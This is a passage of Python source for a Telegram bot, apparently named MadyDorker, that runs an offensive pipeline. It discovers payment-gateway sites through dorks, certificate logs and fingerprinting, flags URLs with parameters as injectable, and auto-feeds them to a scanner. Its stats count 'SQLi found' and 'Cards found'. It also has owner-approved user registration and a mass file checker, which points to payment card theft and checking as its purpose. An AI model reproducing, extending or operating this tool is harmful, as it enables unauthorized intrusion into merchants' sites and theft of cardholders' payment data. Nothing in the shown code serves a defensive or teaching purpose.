                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"  🎯 <b>Discovery → Scanner Pipeline</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"  💳 Payment sites: <b>{len(results)}</b>\n"
                f"  🔗 Total URLs: <b>{len(urls)}</b>\n"
                f"  💉 With params (injectable): <b>{len(injectable)}</b>\n\n"
                f"  ⚡ Feeding into scanner pipeline now..."
            )
            
            # Process each discovered URL through the pipeline scanner
            batch_results = []
            batch_findings = []
            scanned = 0
            found = 0
            
            for url in urls:
                if not p.payment_discoverer._running and scanned > 0:
                    break
                try:
                    await p._process_url_safe(url, batch_results, batch_findings)
                    scanned += 1
                    if batch_findings:
                        new_found = len(batch_findings) - found
                        found = len(batch_findings)
                        if new_found > 0 and scanned % 10 == 0:
                            await _report(
                                f"⚡ Scanning {scanned}/{len(urls)}: "
                                f"<b>{found}</b> findings so far"
                            )
                except Exception as e:
                    logger.debug(f"[PayDiscover] Scan error for {url}: {e}")
                
            await _report(
                f"✅ <b>Payment Discovery Scan Complete</b>\n\n"
                f"🔍 Scanned: {scanned}/{len(urls)} sites\n"
                f"🎯 Findings: {found}\n"
                f"\n{p.payment_discoverer.get_stats_summary()}"
            )
            
        except asyncio.CancelledError:
            await _report("🛑 Payment discovery cancelled.")
        except Exception as e:
            logger.error(f"[PayDiscover] Error: {e}", exc_info=True)
            await _report(f"❌ Discovery error: {e}")
    
    _pay_discover_task = asyncio.create_task(_run_discovery())
    
    await update.message.reply_text(
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"  🎯 <b>Payment Site Discovery Started</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"  Methods: <b>{', '.join(methods)}</b>\n"
        f"  Gateways: <b>{', '.join(gateways) if gateways else 'All 13'}</b>\n\n"
        f"  Phase 1: Dork discovery (payment JS includes)\n"
        f"  Phase 2: CT log subdomain search\n"
        f"  Phase 3: Technology fingerprint search\n"
        f"  Phase 4: Backlink expansion (if selected)\n"
        f"  Phase 5: Store directories (if selected)\n"
        f"  Phase 6: Auto-scan all discovered sites\n\n"
        f"  /paydiscover all — run ALL 6 methods\n"
        f"  Use /paystop to cancel | /paystats for progress",
        parse_mode="HTML",
    )


async def cmd_paystop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paystop command — stop payment discovery."""
    if not await require_owner(update): return
    global _pay_discover_task
    
    p = get_pipeline()
    if p.payment_discoverer:
        p.payment_discoverer.stop()
    
    if _pay_discover_task and not _pay_discover_task.done():
        _pay_discover_task.cancel()
        await update.message.reply_text("🛑 Payment discovery stopping...")
    else:
        await update.message.reply_text("ℹ️ No payment discovery running.")


async def cmd_paystats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paystats command — show payment discovery stats."""
    if not await require_owner(update): return
    
    p = get_pipeline()
    
    # Always show DB stats even if no discoverer running
    db_stats = p.db.get_payment_stats() if hasattr(p.db, 'get_payment_stats') else None
    
    d = p.payment_discoverer
    running = "🟢 Running" if (d and d._running) else "🔴 Stopped"
    
    # Live session stats
    session_lines = ""
    gw_lines = []
    top_sites = []
    
    if d and d.discovered:
        for gw, count in sorted(
            d.stats["gateways_found"].items(),
            key=lambda x: x[1], reverse=True
        )[:15]:
            gw_lines.append(f"  {gw}: <b>{count}</b>")
        
        for site in sorted(d.discovered.values(), key=lambda s: s.confidence, reverse=True)[:10]:
            top_sites.append(
                f"  {'💉' if site.has_params else '🌐'} {site.domain} "
                f"({site.gateway}, {site.confidence:.0%})"
            )
        
        session_lines = (
            f"\n<b>📡 Live Session:</b> {running}\n"
            f"  🔍 Dork queries: {d.stats['dork_queries']}\n"
            f"  📜 CT queries: {d.stats['ct_queries']}\n"
            f"  🔗 Backlink queries: {d.stats.get('backlink_queries', 0)}\n"
            f"  🏪 Directory queries: {d.stats.get('directory_queries', 0)}\n"
            f"  🔎 HTML verified: {d.stats['html_scans']}\n"
            f"  🔗 URLs checked: {d.stats['urls_checked']}\n"
            f"  💳 Session sites: {d.found_count}\n"
        )
    
    # DB aggregate stats
    db_lines = ""
    if db_stats:
        db_gw = "\n".join(f"  {gw}: <b>{cnt}</b>" for gw, cnt in list(db_stats.get('gateways', {}).items())[:10])
        db_lines = (
            f"\n<b>📦 Database (all-time):</b>\n"
            f"  💳 Total sites: <b>{db_stats['total']}</b>\n"
            f"  ✅ Active: {db_stats['active']}\n"
            f"  💉 Injectable: {db_stats['injectable']}\n"
            f"  🔓 SQLi found: {db_stats['total_sqli']}\n"
            f"  💳 Cards found: {db_stats['total_cards']}\n"
            f"  🔍 Total scans: {db_stats['total_scans']}\n"
            f"  📊 Avg confidence: {db_stats['avg_confidence']:.0%}\n"
            f"\n<b>DB Gateways:</b>\n{db_gw or '  (none)'}\n"
        )
    
    await update.message.reply_text(
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"  🎯 <b>Payment Discovery Stats</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"{session_lines}"
        f"{db_lines}"
        f"\n<b>Gateway Breakdown (session):</b>\n" + ("\n".join(gw_lines) or "  (none)") +
        f"\n\n<b>Top Sites (session):</b>\n" + ("\n".join(top_sites) or "  (none)"),
        parse_mode="HTML",
    )


# ==================== REGISTRATION COMMANDS ====================

async def cmd_register(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /register command — register for bot access (pending activation)."""
    user = update.effective_user
    user_id = user.id
    logger.info(f"[CMD] /register from user {user_id} (@{user.username}) in chat {update.effective_chat.id}")
    # Owner is always authorized
    if _is_owner(user_id):
        await update.message.reply_text("👑 You are the owner — already authorized.")
        return
    p = get_pipeline()
    already = p.db.is_user_activated(user_id)
    if already:
        await update.message.reply_text("✅ You are already registered and activated.")
        return
    # Register (or re-register) the user
    p.db.register_user(user_id, username=user.username, first_name=user.first_name)
    # Tell the user to wait
    await update.message.reply_text(
        "📋 <b>Registration Submitted</b>\n\n"
        "⏳ The owner has been notified.\n"
        "You'll receive a message once you're approved.",
        parse_mode="HTML",
    )
    # Send rich approval request to the owner via DM
    owner_id = _get_owner_id()
    keyboard = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("✅ Approve", callback_data=f"reg_approve_{user_id}"),
            InlineKeyboardButton("❌ Deny", callback_data=f"reg_deny_{user_id}"),
        ]
    ])
    try:
        await context.bot.send_message(
            chat_id=owner_id,
            text=(
                "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                "  🆕 <b>New Registration Request</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"  👤 <b>Name:</b> {user.first_name or 'N/A'} {user.last_name or ''}\n"
                f"  📛 <b>Username:</b> @{user.username or 'N/A'}\n"
                f"  🆔 <b>User ID:</b> <code>{user_id}</code>\n"
                f"  💬 <b>From Chat:</b> <code>{update.effective_chat.id}</code>\n\n"
                "  Tap below to approve or deny access."
            ),
            parse_mode="HTML",
            reply_markup=keyboard,
        )
    except Exception as e:
        logger.error(f"Failed to notify owner about registration: {e}")


async def reg_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle Approve/Deny button presses for registration requests."""
    query = update.callback_query
    user_id = query.from_user.id
    if not _is_owner(user_id):
        await query.answer("⛔ Only the owner can do this.", show_alert=True)
        return
    data = query.data  # reg_approve_12345 or reg_deny_12345
    action, target_id_str = data.rsplit("_", 1)
    try:
        target_id = int(target_id_str)
    except ValueError:
        await query.answer("❌ Invalid user ID.", show_alert=True)
        return
    p = get_pipeline()
    if "approve" in action:
        success = p.db.activate_user(target_id, activated_by=user_id)
        if success:
            await query.answer("✅ User approved!")
            await query.edit_message_text(
                query.message.text_html + "\n\n✅ <b>APPROVED</b>",
                parse_mode="HTML",
            )
            # Notify the user they've been approved
            try:
                await context.bot.send_message(
                    chat_id=target_id,
                    text=(
                        "🎉 <b>Access Granted!</b>\n\n"
                        "Your registration has been approved.\n"
                        "Use /start to access the bot menu."
                    ),
                    parse_mode="HTML",
                )
            except Exception:
                pass  # User may have blocked the bot
        else:
            await query.answer("❌ User not found in DB — they may need to /register again.", show_alert=True)
    else:  # deny
        p.db.deactivate_user(target_id)
        await query.answer("🚫 User denied.")
        await query.edit_message_text(
            query.message.text_html + "\n\n🚫 <b>DENIED</b>",
            parse_mode="HTML",
        )
        # Notify the user they've been denied
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text="❌ Your registration request was denied.",
            )
        except Exception as e:
            logger.debug(f"sending registration denial: {e}")


async def cmd_activate(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /activate <user_id> command — owner-only, activate a registered user."""
    if not await require_owner(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: /activate <user_id>")
        return
    try:
        target_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID. Must be a number.")
        return
    p = get_pipeline()
    success = p.db.activate_user(target_id, activated_by=update.effective_user.id)
    if success:
        await update.message.reply_text(f"✅ User <code>{target_id}</code> has been activated.", parse_mode="HTML")
    else:
        await update.message.reply_text(
            f"❌ User <code>{target_id}</code> not found.\n"
            f"They must /register first.",
            parse_mode="HTML",
        )


async def cmd_deactivate(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /deactivate <user_id> command — owner-only, deactivate a user."""
    if not await require_owner(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: /deactivate <user_id>")
        return
    try:
        target_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID. Must be a number.")
        return
    if _is_owner(target_id):
        await update.message.reply_text("❌ Cannot deactivate the owner.")
        return
    p = get_pipeline()
    success = p.db.deactivate_user(target_id)
    if success:
        await update.message.reply_text(f"🚫 User <code>{target_id}</code> has been deactivated.", parse_mode="HTML")
    else:
        await update.message.reply_text(f"❌ User <code>{target_id}</code> not found.", parse_mode="HTML")


async def cmd_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /users command — owner-only, list all registered users."""
    if not await require_owner(update):
        return
    p = get_pipeline()
    users = p.db.get_registered_users()
    if not users:
        await update.message.reply_text("📋 No registered users yet.")
        return
    lines = ["<b>📋 Registered Users</b>\n"]
    for u in users:
        uid, uname, fname, activated, role, reg_at, act_at, act_by = u
        status = "✅ Active" if activated else "⏳ Pending"
        role_badge = "👑" if role == "owner" else "👤"
        line = f"{role_badge} <code>{uid}</code> — @{uname or 'N/A'} ({fname or 'N/A'}) — {status}"
        if role != "user":
            line += f" [{role}]"
        lines.append(line)
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")


async def cmd_myid(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /myid command — show your Telegram User ID."""
    user = update.effective_user
    await update.message.reply_text(
        f"🆔 <b>Your Telegram Info</b>\n\n"
        f"User ID: <code>{user.id}</code>\n"
        f"Username: @{user.username or 'N/A'}\n"
        f"Name: {user.first_name or 'N/A'}",
        parse_mode="HTML",
    )


  # ==================== ENTRY POINT ==


def main(config: DorkerConfig = None):
    """Main entry point. Pass a config to override defaults."""
    config = config or DorkerConfig()

    if not config.telegram_bot_token:
        logger.error(
            "No bot token configured! Set DORKER_BOT_TOKEN or update config_v3.py"
        )
        sys.exit(1)

    if not HAS_PTB:
        logger.warning(
            "python-telegram-bot not installed, running pipeline without bot interface"
        )
        # Run pipeline directly
        global pipeline
        pipeline = MadyDorkerPipeline(config)
        try:
            asyncio.run(pipeline.start())
        finally:
            # CRITICAL FIX #5: Cleanup all session pools at exit
            asyncio.run(cleanup_all_pools())
        return

    logger.info(f"Starting MadyDorker v{VERSION} Telegram Bot...")

    # SIGHUP handler for hot-reload from command line (kill -HUP <pid>)
    def _sighup_handler(signum, frame):
        logger.info("[SIGHUP] Received — triggering hot reload...")
        try:
            p = get_pipeline()
            results = p.hot_reload()
            logger.info(f"[SIGHUP] Hot reload results: {results}")
        except Exception as e:
            logger.error(f"[SIGHUP] Hot reload failed: {e}")

    signal.signal(signal.SIGHUP, _sighup_handler)

    app = Application.builder().token(config.telegram_bot_token).build()

    # Register handlers (work in both DM and group chats)
    chat_filter = (
        filters.ChatType.PRIVATE | filters.ChatType.GROUP | filters.ChatType.SUPERGROUP
    )

    # /start and /help work everywhere (no chat_filter) — needed for registration flow
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_start))
    app.add_handler(CallbackQueryHandler(menu_callback, pattern=r"^menu_"))
    app.add_handler(CallbackQueryHandler(reg_callback, pattern=r"^reg_(approve|deny)_"))

    # Phase 8b: Mass bulk file checker
    app.add_handler(MessageHandler(
        filters.Document.TXT | filters.Document.FileExtension("csv"),
        _handle_feed_upload,
    ))
    app.add_handler(CommandHandler("masschk", cmd_masschk, filters=chat_filter))

    # Register all Phase 1-8b command handlers from pipeline/reporting.py
    import pipeline.reporting as _rep_module
    _rep_module.register_handlers(app, chat_filter)

    # Ensure owner is always registered & activated
    _owner_p = get_pipeline(config)
    _owner_p.db.ensure_owner(config.owner_user_id)
    logger.info(f"Owner user {config.owner_user_id} ensured in registered_users.")

    # CRITICAL: seed reporting.py's pipeline singleton with the same instance
    # (reporting.py has its own get_pipeline/pipeline global — without this,
    #  any handler that calls reporting.get_pipeline() with no config crashes)
    _rep_module.pipeline = _owner_p

    # Auto-start pipeline on boot if configured
    if config.auto_start_pipeline:

        async def post_init(application: Application) -> None:
            # Suppress known-harmless asyncio Future noise from Playwright/subprocess GC
            _IGNORED_FUTURE_MSGS = (
                "TargetClosedError",
                "Target page, context or browser has been closed",
                "BaseSubprocessTransport",
            )
            def _asyncio_exc_handler(loop, ctx):
                exc = ctx.get("exception")
                msg = ctx.get("message", "")
                exc_str = repr(exc) if exc else ""
                if any(s in exc_str or s in msg for s in _IGNORED_FUTURE_MSGS):
                    return  # silently drop known cleanup noise
                loop.default_exception_handler(ctx)
            asyncio.get_event_loop().set_exception_handler(_asyncio_exc_handler)

            global pipeline_task
            p = get_pipeline(config)
            # Send progress to the channel; fall back to owner DM
            _auto_chat = int(config.telegram_group_id or config.telegram_chat_id)
            p.set_telegram_context(application.bot, _auto_chat, report_group_id=_auto_chat)
            logger.info("Auto-starting pipeline (auto_start_pipeline=True)...")
            pipeline_task = asyncio.create_task(p.start())

            # v8.4.2: Start WebApp server alongside bot
            if HAS_WEBAPP and getattr(config, 'webapp_enabled', True):
                try:
                    _wp = getattr(config, 'webapp_port', 8443)
                    _wh = getattr(config, 'webapp_host', '0.0.0.0')
                    _wk = getattr(config, 'webapp_api_key', '')
                    p._webapp = MadyWebApp(p, host=_wh, port=_wp, api_key=_wk)
                    await p._webapp.start()
                except Exception as e:
                    logger.error(f"WebApp server failed to start: {e}")

        app.post_init = post_init

    # CRITICAL FIX #5: Cleanup all session pools at shutdown
    async def post_shutdown(application: Application) -> None:
        logger.info("[Shutdown] Cleaning up session pools...")
        await cleanup_all_pools()
        logger.info("[Shutdown] Session pools cleaned up")

    app.post_shutdown = post_shutdown

    # Global error handler — logs unhandled exceptions but keeps running
    async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
        err_msg = str(context.error) if context.error else "unknown"
        # Log but don't crash on transient Telegram API errors (502, 504, network hiccups)
        if any(s in err_msg.lower() for s in ("bad gateway", "gateway timeout", "timed out", "connection reset")):
            cmd = getattr(getattr(update, "message", None), "text", "?") if update else "?"
            logger.warning(f"Transient Telegram error for [{cmd}]: {err_msg}")
            return
        logger.error(f"Unhandled exception: {context.error}", exc_info=context.error)
    app.add_error_handler(_error_handler)

    logger.info("Bot handlers registered, starting polling...")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
